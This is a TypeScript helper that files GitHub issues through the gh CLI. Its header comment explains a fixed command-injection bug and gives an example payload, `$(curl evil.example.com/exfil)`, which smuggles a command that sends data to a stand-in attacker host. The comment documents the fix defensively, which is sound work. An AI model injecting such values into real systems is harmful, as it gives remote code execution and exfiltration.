/**
 * Shared `gh` CLI helper for issue escalation (#102, #231, OPEA-344).
 *
 * Extracted from app/api/v1/issues/report/route.ts so the security-sensitive
 * argv-based invocation lives in exactly one place — both the automatic
 * report path and the manual "create GitHub issue" action on an existing
 * issue (app/api/v1/issues/[id]/github/route.ts) call the same function.
 *
 * Pre-fix (OPEA-344) this used `execSync` with a shell-interpolated command
 * string. The `safeTitle` regex only escaped `"` and `` ` ``, missing
 * `$(...)` command substitution and `${...}` parameter expansion. A title
 * like `$(curl evil.example.com/exfil)` would execute during shell
 * expansion, giving the requester full RCE on the dashboard server.
 *
 * The fix routes every argument through `spawnSync`'s argv array so the
 * shell never parses any value — `gh` receives `--title $(payload)` as a
 * literal string and refuses to interpret it. The body still goes via
 * `--body-file` to keep the issue body out of any command line entirely.
 */

import { spawnSync } from 'child_process';
import { logger } from '@/lib/logger';

// Issues always created in SkyNet repo; solutionRepo (where reported)
// indicates where the fix/PR should go instead.
export const ISSUES_REPO = 'AnilChinchawale/XDCNetOwn';

export function createGitHubIssue(
  repo: string,
  title: string,
  body: string,
  labels: string[]
): string | null {
  const fs = require('fs');
  const tmpBody = `/tmp/gh-issue-${Date.now()}-${process.pid}.md`;

  try {
    fs.writeFileSync(tmpBody, body);

    // GitHub caps issue titles at 256 chars. Slice defensively; no need
    // to escape any character because args are passed via argv, not
    // through a shell.
    const safeTitle = title.slice(0, 200);

    const buildArgs = (withLabels: boolean): string[] => {
      const args = [
        'issue', 'create',
        '--repo', repo,
        '--title', safeTitle,
        '--body-file', tmpBody,
      ];
      if (withLabels) {
        for (const l of labels) {
          args.push('-l', l);
        }
      }
      return args;
    };

    // Try with labels first; fall back to no labels on non-zero exit
    // (covers the "label doesn't exist on repo" failure mode the old
    // execSync version handled via try/catch).
    let r = spawnSync('gh', buildArgs(true), {
      timeout: 30000,
      encoding: 'utf-8',
    });
    if (r.status !== 0) {
      r = spawnSync('gh', buildArgs(false), {
        timeout: 30000,
        encoding: 'utf-8',
      });
    }

    if (r.status !== 0) {
      logger.error(
        `gh issue create failed: exit=${r.status} signal=${r.signal} stderr=${(r.stderr || '').slice(0, 500)}`
      );
      return null;
    }

    return (r.stdout || '').trim() || null;
  } catch (e) {
    logger.error('Failed to create GitHub issue:', e instanceof Error ? e : new Error(String(e)));
    return null;
  } finally {
    try { fs.unlinkSync(tmpBody); } catch {}
  }
}
